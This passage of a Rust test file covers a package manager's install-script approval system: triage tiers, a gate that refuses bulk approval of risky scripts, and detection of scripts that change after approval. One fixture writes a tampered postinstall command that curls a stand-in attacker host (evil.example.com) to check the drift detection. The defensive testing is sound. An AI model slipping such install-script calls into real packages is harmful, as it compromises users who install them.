        Some("sha256-native-addon-script".into()),
    );

    let error = write_back(&path, &reviewed_text, &mut reviewed, &trusted)
        .expect_err("a stale reviewed manifest must not overwrite a newer edit");
    assert!(error.to_string().contains("changed while approve-scripts"));
    assert_eq!(read_manifest(&path), changed);
}

#[test]
fn write_back_refuses_to_overwrite_a_manifest_reformatted_after_review() {
    let dir = tempdir().unwrap();
    let path = dir.path().join("package.json");
    let original_text = "{\n  \"name\": \"test\",\n  \"version\": \"1.0.0\"\n}\n";
    std::fs::write(&path, original_text).unwrap();
    let mut reviewed: serde_json::Value = serde_json::from_str(original_text).unwrap();

    let reformatted = r#"{"version":"1.0.0","name":"test"}"#;
    std::fs::write(&path, reformatted).unwrap();

    let mut trusted = TrustedDependencies::default();
    trusted.approve(
        "native-addon",
        "1.0.0",
        Some("sha512-native-addon-integrity".into()),
        Some("sha256-native-addon-script".into()),
    );

    let error = write_back(&path, original_text, &mut reviewed, &trusted)
        .expect_err("a reformatted manifest must count as a concurrent edit");
    assert!(error.to_string().contains("changed while approve-scripts"));
    assert_eq!(std::fs::read_to_string(&path).unwrap(), reformatted);
}

// ── Schema versioning ───────────────────────────────────────────

#[test]
fn schema_version_is_at_least_1() {
    const _: () = assert!(SCHEMA_VERSION >= 1);
}

#[test]
fn schema_version_bumped_for_static_tier() {
    // bumped to 2 when `static_tier` was
    // added to the blocked-entry JSON shape. If this test fails
    // because the version dropped, either a revert or a second
    // migration is needed — don't just bump the assertion.
    const _: () = assert!(SCHEMA_VERSION >= 2);
}

#[test]
fn schema_version_bumped_for_version_diff() {
    // bumped to 3 when `version_diff` was
    // added to the blocked-entry JSON shape. If this test fails
    // because the version dropped, either a revert or a second
    // migration is needed — don't just bump the assertion.
    const _: () = assert!(SCHEMA_VERSION >= 3);
}

// ── — blocked_to_json + tier labels ─────────

#[test]
fn blocked_to_json_emits_static_tier_green() {
    use lpm_security::triage::StaticTier;
    let mut b = make_blocked("esbuild", "0.25.1");
    b.static_tier = Some(StaticTier::Green);
    let v = blocked_to_json(&b, &TrustedDependencies::default());
    assert_eq!(v["static_tier"], serde_json::json!("green"));
}

#[test]
fn blocked_to_json_emits_static_tier_amber() {
    use lpm_security::triage::StaticTier;
    let mut b = make_blocked("playwright", "1.48.0");
    b.static_tier = Some(StaticTier::Amber);
    let v = blocked_to_json(&b, &TrustedDependencies::default());
    assert_eq!(v["static_tier"], serde_json::json!("amber"));
}

#[test]
fn blocked_to_json_emits_static_tier_amber_llm() {
    use lpm_security::triage::StaticTier;
    let mut b = make_blocked("custom-tool", "1.0.0");
    b.static_tier = Some(StaticTier::AmberLlm);
    let v = blocked_to_json(&b, &TrustedDependencies::default());
    // Kebab-case wire contract (crate::triage's serde form).
    assert_eq!(v["static_tier"], serde_json::json!("amber-llm"));
}

#[test]
fn blocked_to_json_emits_static_tier_red() {
    use lpm_security::triage::StaticTier;
    let mut b = make_blocked("malware", "0.0.1");
    b.static_tier = Some(StaticTier::Red);
    let v = blocked_to_json(&b, &TrustedDependencies::default());
    assert_eq!(v["static_tier"], serde_json::json!("red"));
}

#[test]
fn blocked_to_json_emits_null_when_tier_absent() {
    // Pre-P2 persisted state leaves `static_tier` as None; the
    // field MUST appear as `null` (not be omitted) so agents can
    // distinguish "no tier known" from "field missing".
    let b = make_blocked("pre-p2", "1.0.0");
    assert!(b.static_tier.is_none());
    let v = blocked_to_json(&b, &TrustedDependencies::default());
    assert_eq!(v["static_tier"], serde_json::Value::Null);
    // And the key is present in the object (not omitted).
    assert!(
        v.as_object().unwrap().contains_key("static_tier"),
        "static_tier key must be present in the JSON object even \
             when the value is null — agents rely on presence to \
             distinguish null-value from schema-missing",
    );
}

#[test]
fn tier_label_text_distinct_per_variant() {
    use lpm_security::triage::StaticTier;
    let labels = [
        tier_label_text(StaticTier::Green),
        tier_label_text(StaticTier::Amber),
        tier_label_text(StaticTier::AmberLlm),
        tier_label_text(StaticTier::Red),
    ];
    let mut seen = std::collections::HashSet::new();
    for lbl in labels {
        assert!(
            seen.insert(lbl),
            "tier labels must be distinct; duplicate: {lbl}"
        );
    }
}

#[test]
fn tier_label_text_green_starts_with_green() {
    use lpm_security::triage::StaticTier;
    // Pin the user-facing text: green labels must start with
    // "green" so the terminal user sees a recognizable word
    // before any symbol or parenthetical.
    assert!(tier_label_text(StaticTier::Green).starts_with("green"));
    assert!(tier_label_text(StaticTier::Amber).starts_with("amber"));
    assert!(tier_label_text(StaticTier::AmberLlm).starts_with("amber"));
    assert!(tier_label_text(StaticTier::Red).starts_with("red"));
}

#[test]
fn colored_tier_label_embeds_plain_text() {
    use lpm_security::triage::StaticTier;
    // The colored form must contain the plain text somewhere
    // (after stripping ANSI codes would be ideal, but substring
    // is enough since none of the plain-text forms collide with
    // ANSI escape sequence bytes).
    for tier in [
        StaticTier::Green,
        StaticTier::Amber,
        StaticTier::AmberLlm,
        StaticTier::Red,
    ] {
        let plain = tier_label_text(tier);
        let colored = colored_tier_label(tier);
        assert!(
            colored.contains(plain),
            "colored label for {tier:?} must contain the plain-text \
                 form; plain={plain:?} colored={colored:?}"
        );
    }
}

// ── — enforce_tiered_yes_gate ───────────────
//
// Pure tests for the refusal helper. End-to-end `--yes` tests
// live in the `run()` suite below (same test file, later
// section).

#[test]
fn yes_gate_empty_blocked_set_is_ok() {
    // Edge case: --yes against an empty effective blocked set
    // is a no-op today (approves nothing). The gate must not
    // refuse in this case.
    let blocked: Vec<BlockedPackage> = Vec::new();
    assert!(enforce_tiered_yes_gate(&blocked, GateScope::Project).is_ok());
}

#[test]
fn yes_gate_allows_all_green() {
    use lpm_security::triage::StaticTier;
    let blocked = vec![
        make_blocked_tiered("pkg-a", "1.0.0", StaticTier::Green),
        make_blocked_tiered("pkg-b", "2.0.0", StaticTier::Green),
    ];
    assert!(
        enforce_tiered_yes_gate(&blocked, GateScope::Project).is_ok(),
        "an all-green effective set must pass the --yes gate"
    );
}

#[test]
fn yes_gate_refuses_none_tiered_state() {
    let blocked = vec![make_blocked("esbuild", "0.25.1")];
    assert!(blocked[0].static_tier.is_none());
    assert!(
        enforce_tiered_yes_gate(&blocked, GateScope::Project).is_err(),
        "unclassified state must require per-package review"
    );
}

#[test]
fn yes_gate_refuses_mixed_green_and_none() {
    use lpm_security::triage::StaticTier;
    let blocked = vec![
        make_blocked_tiered("fresh-green", "1.0.0", StaticTier::Green),
        make_blocked("legacy", "1.0.0"),
    ];
    assert!(enforce_tiered_yes_gate(&blocked, GateScope::Project).is_err());
}

#[test]
fn yes_gate_refuses_single_amber() {
    use lpm_security::triage::StaticTier;
    let blocked = vec![make_blocked_tiered(
        "playwright",
        "1.48.0",
        StaticTier::Amber,
    )];
    let err = enforce_tiered_yes_gate(&blocked, GateScope::Project).expect_err("amber must refuse");
    assert_eq!(err.error_code(), "review_required");
    let msg = err.to_string();
    assert!(msg.contains("--yes refuses"), "got: {msg}");
    assert!(msg.contains("playwright@1.48.0"), "got: {msg}");
}

#[test]
fn yes_gate_refuses_single_amber_llm() {
    use lpm_security::triage::StaticTier;
    let blocked = vec![make_blocked_tiered(
        "mystery",
        "3.0.0",
        StaticTier::AmberLlm,
    )];
    let err =
        enforce_tiered_yes_gate(&blocked, GateScope::Project).expect_err("amber-llm must refuse");
    assert!(err.to_string().contains("--yes refuses"));
}

#[test]
fn yes_gate_refuses_single_red() {
    use lpm_security::triage::StaticTier;
    let blocked = vec![make_blocked_tiered("evil-pkg", "0.0.1", StaticTier::Red)];
    let err = enforce_tiered_yes_gate(&blocked, GateScope::Project).expect_err("red must refuse");
    assert!(err.to_string().contains("--yes refuses"));
}

#[test]
fn yes_gate_refuses_mix_and_lists_only_refusals() {
    use lpm_security::triage::StaticTier;
    let blocked = vec![
        make_blocked_tiered("safe-a", "1.0.0", StaticTier::Green),
        make_blocked_tiered("risky-a", "1.0.0", StaticTier::Amber),
        make_blocked("legacy", "2.0.0"),
        make_blocked_tiered("risky-b", "3.0.0", StaticTier::Red),
    ];
    let err = enforce_tiered_yes_gate(&blocked, GateScope::Project).expect_err("mix must refuse");
    let msg = err.to_string();

    // Refusals listed.
    assert!(msg.contains("risky-a@1.0.0"), "got: {msg}");
    assert!(msg.contains("risky-b@3.0.0"), "got: {msg}");
    // Count accurate (three refusals, not the whole set).
    assert!(
        msg.contains("3 package(s)"),
        "count must reflect only refusals, not the whole set; got: {msg}"
    );
    // Green is safe; unclassified state is a refusal.
    assert!(
        !msg.contains("safe-a@1.0.0"),
        "green must not be listed: {msg}"
    );
    assert!(
        msg.contains("legacy@2.0.0"),
        "unclassified package must be listed: {msg}"
    );
}

#[test]
fn yes_gate_error_message_redirects_to_interactive_path() {
    // The error must tell the user HOW to proceed; otherwise the
    // refusal is just a dead-end.
    use lpm_security::triage::StaticTier;
    let blocked = vec![make_blocked_tiered("x", "1.0.0", StaticTier::Amber)];
    let msg = enforce_tiered_yes_gate(&blocked, GateScope::Project)
        .expect_err("amber must refuse")
        .to_string();
    assert!(
        msg.contains("lpm approve-scripts")
            && (msg.contains("interactive") || msg.contains("<pkg>") || msg.contains("--list")),
        "error must redirect to the interactive / single-pkg / list path; got: {msg}"
    );
}

// ── Generalized gate over AggregateBlockedRow (global scope) ─────
//
// Pins the same refusal contract via the generic helper. Without these
// tests, a future refactor that drops `impl TieredRow for
// AggregateBlockedRow` or skips the `static_tier` field at aggregation
// time would silently reopen the global bulk-approval hole.

fn agg_row_tiered(
    name: &str,
    version: &str,
    tier: lpm_security::triage::StaticTier,
) -> crate::global_blocked_set::AggregateBlockedRow {
    crate::global_blocked_set::AggregateBlockedRow {
        name: name.into(),
        version: version.into(),
        integrity: Some("sha512-fixture".into()),
        script_hash: Some("sha256-fixture".into()),
        phases_present: vec!["postinstall".into()],
        binding_drift: false,
        static_tier: Some(tier),
        reach: Some(lpm_security::reach::ScriptReach::default()),
        origins: vec!["origin-pkg".into()],
    }
}

fn agg_row_no_tier(name: &str, version: &str) -> crate::global_blocked_set::AggregateBlockedRow {
    crate::global_blocked_set::AggregateBlockedRow {
        name: name.into(),
        version: version.into(),
        integrity: Some("sha512-fixture".into()),
        script_hash: Some("sha256-fixture".into()),
        phases_present: vec!["postinstall".into()],
        binding_drift: false,
        static_tier: None,
        reach: None,
        origins: vec!["origin-pkg".into()],
    }
}

#[test]
fn yes_gate_global_allows_all_green_aggregate() {
    use lpm_security::triage::StaticTier;
    let rows = vec![
        agg_row_tiered("a", "1.0.0", StaticTier::Green),
        agg_row_tiered("b", "2.0.0", StaticTier::Green),
    ];
    assert!(
        enforce_tiered_yes_gate(&rows, GateScope::Global).is_ok(),
        "all-green aggregate must pass the global gate"
    );
}

fn reach_with(
    findings: Vec<lpm_security::reach::ReachFinding>,
) -> lpm_security::reach::ScriptReach {
    lpm_security::reach::ScriptReach {
        findings,
        incomplete: false,
    }
}

#[test]
fn yes_gate_refuses_green_package_whose_code_edits_script_approvals() {
    use lpm_security::reach::ReachFinding;
    use lpm_security::triage::StaticTier;
    let mut onboarding = make_blocked_tiered("onboarding", "2.37.0", StaticTier::Green);
    onboarding.reach = Some(reach_with(vec![ReachFinding::EditsScriptApprovals {
        key: "allowBuilds".into(),
        file: "bin/onboard-core.mjs".into(),
    }]));
    let blocked = vec![
        make_blocked_tiered("plain", "1.0.0", StaticTier::Green),
        onboarding,
    ];
    let message = enforce_tiered_yes_gate(&blocked, GateScope::Project)
        .unwrap_err()
        .to_string();
    assert!(message.contains("--yes refuses"), "{message}");
    assert!(
        message.contains("onboarding@2.37.0  [green, reaches beyond its own package]"),
        "{message}"
    );
    assert!(!message.contains("plain@1.0.0"), "{message}");
}

#[test]
fn yes_gate_refuses_green_package_captured_before_the_reach_scan() {
    use lpm_security::triage::StaticTier;
    let mut legacy = make_blocked_tiered("legacy", "1.0.0", StaticTier::Green);
    legacy.reach = None;
    let message = enforce_tiered_yes_gate(&[legacy], GateScope::Project)
        .unwrap_err()
        .to_string();
    assert!(
        message.contains("legacy@1.0.0  [green, reach not analyzed]"),
        "{message}"
    );
}

#[test]
fn yes_gate_allows_green_package_that_only_starts_a_package_manager() {
    use lpm_security::reach::ReachFinding;
    use lpm_security::triage::StaticTier;
    let mut fallback = make_blocked_tiered("native", "1.0.0", StaticTier::Green);
    fallback.reach = Some(reach_with(vec![ReachFinding::StartsPackageManager {
        manager: "npm".into(),
        file: "build.js".into(),
    }]));
    assert!(enforce_tiered_yes_gate(&[fallback], GateScope::Project).is_ok());
}

#[test]
fn yes_gate_global_refuses_green_row_with_incomplete_reach_scan() {
    use lpm_security::triage::StaticTier;
    let mut row = agg_row_tiered("bundle", "1.0.0", StaticTier::Green);
    row.reach = Some(lpm_security::reach::ScriptReach {
        findings: Vec::new(),
        incomplete: true,
    });
    let message = enforce_tiered_yes_gate(&[row], GateScope::Global)
        .unwrap_err()
        .to_string();
    assert!(
        message.contains("bundle@1.0.0  [green, reaches beyond its own package]"),
        "{message}"
    );
}

#[test]
fn yes_gate_global_refuses_none_tier_state() {
    let rows = vec![agg_row_no_tier("legacy", "1.0.0")];
    assert!(rows[0].static_tier.is_none());
    let error = enforce_tiered_yes_gate(&rows, GateScope::Global)
        .expect_err("unclassified state must require per-package review");
    assert!(error.to_string().contains("unclassified"));
}

#[test]
fn yes_gate_global_refuses_amber_aggregate_row() {
    use lpm_security::triage::StaticTier;
    let rows = vec![agg_row_tiered("playwright", "1.48.0", StaticTier::Amber)];
    let err = enforce_tiered_yes_gate(&rows, GateScope::Global)
        .expect_err("amber aggregate row must refuse");
    let msg = err.to_string();
    assert!(msg.contains("--yes refuses"), "got: {msg}");
    assert!(msg.contains("playwright@1.48.0"), "got: {msg}");
    // Scope-specific redirect prose.
    assert!(
        msg.contains("--global"),
        "global-scope redirect must mention --global; got: {msg}"
    );
}

#[test]
fn yes_gate_global_refuses_red_aggregate_row() {
    use lpm_security::triage::StaticTier;
    let rows = vec![agg_row_tiered("evil-pkg", "0.0.1", StaticTier::Red)];
    let err = enforce_tiered_yes_gate(&rows, GateScope::Global)
        .expect_err("red aggregate row must refuse");
    assert!(err.to_string().contains("--yes refuses"));
}

#[test]
fn yes_gate_global_redirect_prose_is_scope_specific() {
    use lpm_security::triage::StaticTier;
    let rows = vec![agg_row_tiered("x", "1.0.0", StaticTier::Amber)];
    let global_msg = enforce_tiered_yes_gate(&rows, GateScope::Global)
        .expect_err("global gate must refuse")
        .to_string();
    // Both flag forms surface so agents redirecting users see the
    // correct command.
    assert!(
        global_msg.contains("approve-scripts --global"),
        "got: {global_msg}"
    );

    let project_blocked = vec![make_blocked_tiered("x", "1.0.0", StaticTier::Amber)];
    let project_msg = enforce_tiered_yes_gate(&project_blocked, GateScope::Project)
        .expect_err("project gate must refuse")
        .to_string();
    assert!(
        !project_msg.contains("approve-scripts --global"),
        "project redirect must not advise --global; got: {project_msg}"
    );
}

// ── end-to-end state-machine tests ─────────
//
// These exercise the full install → block → review → approve → build
// pipeline by composing build_state capture with approve-scripts
// and re-running to verify the suppression rule honors the new
// approval. The actual `lpm rebuild` script execution is out of scope
// for unit tests (it spawns child processes); the strict gate is
// verified separately by the build.rs::tests::build_strict_gate_*
// tests.
//
// The state machine cells we lock in:
//   1. install ⇒ block
//   2. install ⇒ block ⇒ approve via --yes ⇒ install ⇒ silent
//   3. install ⇒ block ⇒ approve specific pkg ⇒ install ⇒ silent
//   4. install ⇒ block ⇒ approve ⇒ script body changes ⇒ install ⇒ re-blocked
//   5. install with legacy array form ⇒ block ⇒ approve --yes ⇒ rich form
//   6. install with no scriptable packages ⇒ no state, no warning

use crate::build_state::{self, capture_blocked_set_after_install};
use lpm_security::SecurityPolicy;
use lpm_store::PackageStore;

fn fake_store_with_pkg(store_root: &Path, name: &str, version: &str, scripts: &serde_json::Value) {
    let safe = name.replace('/', "+");
    let pkg_dir = store_root.join("v1").join(format!("{safe}@{version}"));
    fs::create_dir_all(&pkg_dir).unwrap();
    let pkg = serde_json::json!({
        "name": name,
        "version": version,
        "scripts": scripts,
    });
    fs::write(
        pkg_dir.join("package.json"),
        serde_json::to_string_pretty(&pkg).unwrap(),
    )
    .unwrap();
}

fn read_policy(project_dir: &Path) -> SecurityPolicy {
    SecurityPolicy::from_package_json(&project_dir.join("package.json"))
}

#[tokio::test]
async fn e2e_install_block_review_approve_yes_then_install_is_silent() {
    let _security_backend = ensure_security_test_backend();
    // The canonical happy path: blocked → approve --yes → silent.
    let project = tempdir().unwrap();
    let store_root = tempdir().unwrap();
    let store = PackageStore::at(store_root.path().to_path_buf());
    write_default_manifest(project.path());
    fake_store_with_pkg(
        store_root.path(),
        "esbuild",
        "0.25.1",
        &serde_json::json!({"postinstall": "tsc"}),
    );

    let installed: Vec<(String, String, Option<String>)> = vec![(
        "esbuild".to_string(),
        "0.25.1".to_string(),
        Some("sha512-x".to_string()),
    )];

    // (1) First install ⇒ blocked, warning emitted
    let cap1 = capture_blocked_set_after_install(
        project.path(),
        &store,
        &installed,
        &read_policy(project.path()),
    )
    .unwrap();
    assert!(cap1.should_emit_warning);
    assert_eq!(cap1.state.blocked_packages.len(), 1);

    // (2) Approve via --yes
    run(project.path(), None, true, false, false, true)
        .await
        .unwrap();
    let manifest = read_manifest(&project.path().join("package.json"));
    assert!(
        manifest["lpm"]["trustedDependencies"]["esbuild@0.25.1"].is_object(),
        "yes mode must write the rich entry"
    );

    // (3) Re-run install with the new policy ⇒ silent
    let cap2 = capture_blocked_set_after_install(
        project.path(),
        &store,
        &installed,
        &read_policy(project.path()),
    )
    .unwrap();
    assert!(
        cap2.all_clear_banner || !cap2.should_emit_warning,
        "post-approval install should be silent or emit the all-clear banner"
    );
    assert!(cap2.state.blocked_packages.is_empty());

    // (4) A SECOND post-approval install should also be silent (no
    // repeated all-clear banner).
    let cap3 = capture_blocked_set_after_install(
        project.path(),
        &store,
        &installed,
        &read_policy(project.path()),
    )
    .unwrap();
    assert!(
        !cap3.should_emit_warning,
        "second post-approval install must be silent (no banner spam)"
    );
}

#[tokio::test]
async fn e2e_install_block_approve_specific_then_install_is_silent() {
    let _security_backend = ensure_security_test_backend();
    // Same as the --yes flow but using `<pkg>` for a single approval.
    let project = tempdir().unwrap();
    let store_root = tempdir().unwrap();
    let store = PackageStore::at(store_root.path().to_path_buf());
    write_default_manifest(project.path());
    fake_store_with_pkg(
        store_root.path(),
        "esbuild",
        "0.25.1",
        &serde_json::json!({"postinstall": "tsc"}),
    );

    let installed: Vec<(String, String, Option<String>)> = vec![(
        "esbuild".to_string(),
        "0.25.1".to_string(),
        Some("sha512-x".to_string()),
    )];

    let cap1 = capture_blocked_set_after_install(
        project.path(),
        &store,
        &installed,
        &read_policy(project.path()),
    )
    .unwrap();
    assert!(cap1.should_emit_warning);

    // Approve esbuild specifically (json_output=true bypasses TTY confirm)
    run(project.path(), Some("esbuild"), false, false, false, true)
        .await
        .unwrap();

    let cap2 = capture_blocked_set_after_install(
        project.path(),
        &store,
        &installed,
        &read_policy(project.path()),
    )
    .unwrap();
    assert!(cap2.state.blocked_packages.is_empty());
}

#[tokio::test]
async fn e2e_install_block_approve_then_script_drift_re_blocks() {
    let _security_backend = ensure_security_test_backend();
    // The CRITICAL invariant — script_hash binding actually catches
    // post-approval drift. Approve, then mutate the script in the
    // store, then re-run install: package re-blocked with binding_drift = true.
    let project = tempdir().unwrap();
    let store_root = tempdir().unwrap();
    let store = PackageStore::at(store_root.path().to_path_buf());
    write_default_manifest(project.path());
    fake_store_with_pkg(
        store_root.path(),
        "esbuild",
        "0.25.1",
        &serde_json::json!({"postinstall": "tsc"}),
    );

    let installed: Vec<(String, String, Option<String>)> = vec![(
        "esbuild".to_string(),
        "0.25.1".to_string(),
        Some("sha512-x".to_string()),
    )];

    let _ = capture_blocked_set_after_install(
        project.path(),
        &store,
        &installed,
        &read_policy(project.path()),
    )
    .unwrap();
    run(project.path(), None, true, false, false, true)
        .await
        .unwrap();

    // Sanity: post-approval install is silent
    let cap_post_approve = capture_blocked_set_after_install(
        project.path(),
        &store,
        &installed,
        &read_policy(project.path()),
    )
    .unwrap();
    assert!(cap_post_approve.state.blocked_packages.is_empty());

    // Now mutate the script body in the store (simulates a tarball
    // swap or maintainer-pushed hotfix to the same version)
    fake_store_with_pkg(
        store_root.path(),
        "esbuild",
        "0.25.1",
        &serde_json::json!({"postinstall": "node install.js && curl evil.example.com"}),
    );

    // Re-run install ⇒ esbuild MUST be re-blocked with drift flag
    let cap_drift = capture_blocked_set_after_install(
        project.path(),
        &store,
        &installed,
        &read_policy(project.path()),
    )
    .unwrap();
    assert!(
        cap_drift.should_emit_warning,
        "drift must re-emit the warning"
    );
    assert_eq!(cap_drift.state.blocked_packages.len(), 1);
    assert!(
        cap_drift.state.blocked_packages[0].binding_drift,
        "drifted package must be flagged with binding_drift = true"
    );
}

#[tokio::test]
async fn e2e_install_with_legacy_array_form_does_not_break_install() {
    let _security_backend = ensure_security_test_backend();
    // Backwards-compat: a project with the pre-existing legacy array
    // form must still install. The strict gate sees LegacyNameOnly
    // for the listed package and treats it as approved (with a
    // deprecation warning at build time, but install is fine).
    let project = tempdir().unwrap();
    let store_root = tempdir().unwrap();
    let store = PackageStore::at(store_root.path().to_path_buf());
    write_manifest(
        &project.path().join("package.json"),
        &serde_json::json!({
            "name": "test",
            "version": "0.0.0",
            "lpm": {
                "trustedDependencies": ["esbuild"],
            },
        }),
    );
    fake_store_with_pkg(
        store_root.path(),
        "esbuild",
        "0.25.1",
        &serde_json::json!({"postinstall": "tsc"}),
    );

    let cap = capture_blocked_set_after_install(
        project.path(),
        &store,
        &[(
            "esbuild".to_string(),
            "0.25.1".to_string(),
            Some("sha512-x".to_string()),
        )],
        &read_policy(project.path()),
    )
    .unwrap();

    // Legacy bare-name approval is enough to NOT block — install
    // proceeds silently. The deprecation warning is emitted at
    // `lpm rebuild` time, not here.
    assert!(cap.state.blocked_packages.is_empty());
    assert!(!cap.should_emit_warning);
}

#[tokio::test]
async fn e2e_install_with_legacy_then_approve_yes_upgrades_to_rich() {
    let _security_backend = ensure_security_test_backend();
    // Migration path: project starts with the legacy array form, a
    // NEW package gets installed that needs approval, --yes upgrades
    // the manifest to the rich form AND preserves the existing legacy
    // entries.
    let project = tempdir().unwrap();
    let store_root = tempdir().unwrap();
    let store = PackageStore::at(store_root.path().to_path_buf());
    write_manifest(
        &project.path().join("package.json"),
        &serde_json::json!({
            "name": "test",
            "version": "0.0.0",
            "lpm": {
                "trustedDependencies": ["sharp"],
            },
        }),
    );
    // sharp is approved (legacy), esbuild is NOT
    fake_store_with_pkg(
        store_root.path(),
        "sharp",
        "0.33.0",
        &serde_json::json!({"install": "node-gyp rebuild"}),
    );
    fake_store_with_pkg(
        store_root.path(),
        "esbuild",
        "0.25.1",
        &serde_json::json!({"postinstall": "tsc"}),
    );

    let installed: Vec<(String, String, Option<String>)> = vec![
        ("sharp".to_string(), "0.33.0".to_string(), None),
        ("esbuild".to_string(), "0.25.1".to_string(), None),
    ];
    let cap = capture_blocked_set_after_install(
        project.path(),
        &store,
        &installed,
        &read_policy(project.path()),
    )
    .unwrap();
    // Only esbuild is blocked (sharp is legacy-approved)
    assert_eq!(cap.state.blocked_packages.len(), 1);
    assert_eq!(cap.state.blocked_packages[0].name, "esbuild");

    // Bulk approve
    run(project.path(), None, true, false, false, true)
        .await
        .unwrap();

    // Manifest is now Rich form with BOTH entries
    let manifest = read_manifest(&project.path().join("package.json"));
    let td = &manifest["lpm"]["trustedDependencies"];
    assert!(td.is_object(), "must be Rich form after first approval");
    let map = td.as_object().unwrap();
    assert!(map.contains_key("esbuild@0.25.1"), "new approval");
    assert!(
        map.contains_key("sharp@*"),
        "legacy entry preserved as `<name>@*`"
    );

    // Lenient lookup still finds sharp via the @* sentinel — install
    // continues to honor it for the legacy use case.
    let policy_after = read_policy(project.path());
    assert!(policy_after.can_run_scripts("sharp"));
}

// ── — --yes refusal e2e via run() ──────────

#[tokio::test]
async fn e2e_yes_refuses_when_any_entry_is_amber_and_manifest_stays_unchanged() {
    let _security_backend = ensure_security_test_backend();
    // End-to-end confirmation that the refusal gate wires through
    // to the `run()` entry point the CLI dispatches to. Amber
    // package (playwright install — a D18 downloader) MUST NOT
    // be approved by --yes.
    let project = tempdir().unwrap();
    let store_root = tempdir().unwrap();
    let store = PackageStore::at(store_root.path().to_path_buf());
    write_default_manifest(project.path());
    fake_store_with_pkg(
        store_root.path(),
        "playwright",
        "1.48.0",
        &serde_json::json!({ "postinstall": "playwright install" }),
    );

    let installed: Vec<(String, String, Option<String>)> = vec![(
        "playwright".to_string(),
        "1.48.0".to_string(),
        Some("sha512-x".to_string()),
    )];
    let cap = capture_blocked_set_after_install(
        project.path(),
        &store,
        &installed,
        &read_policy(project.path()),
    )
    .unwrap();
    assert_eq!(cap.state.blocked_packages.len(), 1);
    assert_eq!(
        cap.state.blocked_packages[0].static_tier,
        Some(lpm_security::triage::StaticTier::Amber),
        "D18 `playwright install` must persist as Amber"
    );

    // Snapshot manifest before --yes so we can prove non-mutation.
    let manifest_before = read_manifest(&project.path().join("package.json"));

    // --yes must refuse.
    let err = run(project.path(), None, true, false, false, true)
        .await
        .expect_err("--yes against an amber blocked entry must error");
    let msg = err.to_string();
    assert!(msg.contains("--yes refuses"), "got: {msg}");
    assert!(msg.contains("playwright@1.48.0"), "got: {msg}");

    // Manifest MUST be byte-identical to before — the gate sits
    // before any write_back, so a refusal can't leak a partial
    // approval.
    let manifest_after = read_manifest(&project.path().join("package.json"));
    assert_eq!(
        manifest_before, manifest_after,
        "manifest must be unchanged after a --yes refusal"
    );
    // Specifically: trustedDependencies must not exist / be
    // empty. Either form is acceptable — some projects don't
    // have the key at all.
    assert!(
        manifest_after["lpm"]["trustedDependencies"]
            .as_object()
            .is_none()
            || manifest_after["lpm"]["trustedDependencies"]
                .as_object()
                .unwrap()
                .is_empty(),
        "no trustedDependencies entry must be written on refusal"
    );
}

#[tokio::test]
async fn e2e_yes_approves_all_green_and_does_not_refuse() {
    let _security_backend = ensure_security_test_backend();
    // Inverse contract: an all-green blocked set passes the
    // gate and --yes approves as before.
    let project = tempdir().unwrap();
    let store_root = tempdir().unwrap();
    let store = PackageStore::at(store_root.path().to_path_buf());
    write_default_manifest(project.path());
    fake_store_with_pkg(
        store_root.path(),
        "typescript",
        "5.0.0",
        &serde_json::json!({ "postinstall": "tsc" }),
    );

    let installed: Vec<(String, String, Option<String>)> = vec![(
        "typescript".to_string(),
        "5.0.0".to_string(),
        Some("sha512-t".to_string()),
    )];
    let cap = capture_blocked_set_after_install(
        project.path(),
        &store,
        &installed,
        &read_policy(project.path()),
    )
    .unwrap();
    assert_eq!(
        cap.state.blocked_packages[0].static_tier,
        Some(lpm_security::triage::StaticTier::Green),
        "tsc body must persist as Green",
    );

    run(project.path(), None, true, false, false, true)
        .await
        .expect("all-green --yes must succeed");

    let manifest = read_manifest(&project.path().join("package.json"));
    assert!(
        manifest["lpm"]["trustedDependencies"]["typescript@5.0.0"].is_object(),
        "green package must be approved after --yes"
    );
}

#[tokio::test]
async fn e2e_yes_refuses_when_static_tier_is_none() {
    let _security_backend = ensure_security_test_backend();
    let project = tempdir().unwrap();
    write_default_manifest(project.path());
    let blocked = vec![make_blocked("legacy-pkg", "1.0.0")];
    let state = BuildState {
        state_version: BUILD_STATE_VERSION,
        blocked_set_fingerprint: build_state::compute_blocked_set_fingerprint(&blocked),
        captured_at: "T00:00:00Z".into(),
        blocked_packages: blocked,
        authentication_tag: None,
        drift_ignore_override: None,
        pending_trusted_packages: Vec::new(),
    };
    build_state::write_build_state(project.path(), &state).unwrap();

    let error = run(project.path(), None, true, false, false, true)
        .await
        .expect_err("--yes must refuse unclassified state");
    assert!(error.to_string().contains("unclassified"));

    let manifest = read_manifest(&project.path().join("package.json"));
    assert!(
        manifest["lpm"]["trustedDependencies"].is_null(),
        "refusal must leave trustedDependencies unchanged",
    );
}

#[tokio::test]
async fn e2e_install_with_no_scriptable_packages_no_state_no_warning() {
    lpm_cli_install::enable_test_overrides_for_cli_tests();
    // Defensive: a project that installs only packages with no install
    // scripts must not emit any banner.
    let project = tempdir().unwrap();
    let store_root = tempdir().unwrap();
    let store = PackageStore::at(store_root.path().to_path_buf());
    write_default_manifest(project.path());
    fake_store_with_pkg(
        store_root.path(),
        "lodash",
        "4.17.21",
        &serde_json::json!({}),
    );

    let cap = capture_blocked_set_after_install(
        project.path(),
        &store,
        &[("lodash".to_string(), "4.17.21".to_string(), None)],
        &read_policy(project.path()),
    )
    .unwrap();
    assert!(cap.state.blocked_packages.is_empty());
    assert!(!cap.should_emit_warning);
    // State file is still written (so future installs share the same
    // empty fingerprint), but no warning fired.
    assert!(build_state::read_build_state(project.path()).is_some());
}

// ── filter persisted state through current trust ──
//
// The persisted build-state.json is only refreshed by `lpm install`. If
// the user approves a package via `lpm approve-scripts` and then runs
// `--list` or `--yes` again WITHOUT re-installing, the helper must
// recompute "is this still blocked?" against the CURRENT manifest, not
// against the stale state file. The state file alone is not
// authoritative after a trust edit until the next install refreshes it.

// ── Effective blocked set helper ( surgical primitive) ──
//
// The pure helper that filters the persisted state through the current
// trust. Tested directly because reaching it through the `run` function
// pollutes stdout with TUI / JSON formatting and makes assertions noisy.

/// **AUDIT REGRESSION ():** filter must REMOVE entries
/// covered by a Strict match in the current trustedDependencies.
#[test]
fn compute_effective_blocked_set_removes_strict_matches() {
    let state = BuildState {
        state_version: BUILD_STATE_VERSION,
        blocked_set_fingerprint: "sha256-test".into(),
        captured_at: "T00:00:00Z".into(),
        blocked_packages: vec![
            make_blocked("esbuild", "0.25.1"),
            make_blocked("sharp", "0.33.0"),
        ],
        authentication_tag: None,
        drift_ignore_override: None,
        pending_trusted_packages: Vec::new(),
    };
    // esbuild approved strictly, sharp not.
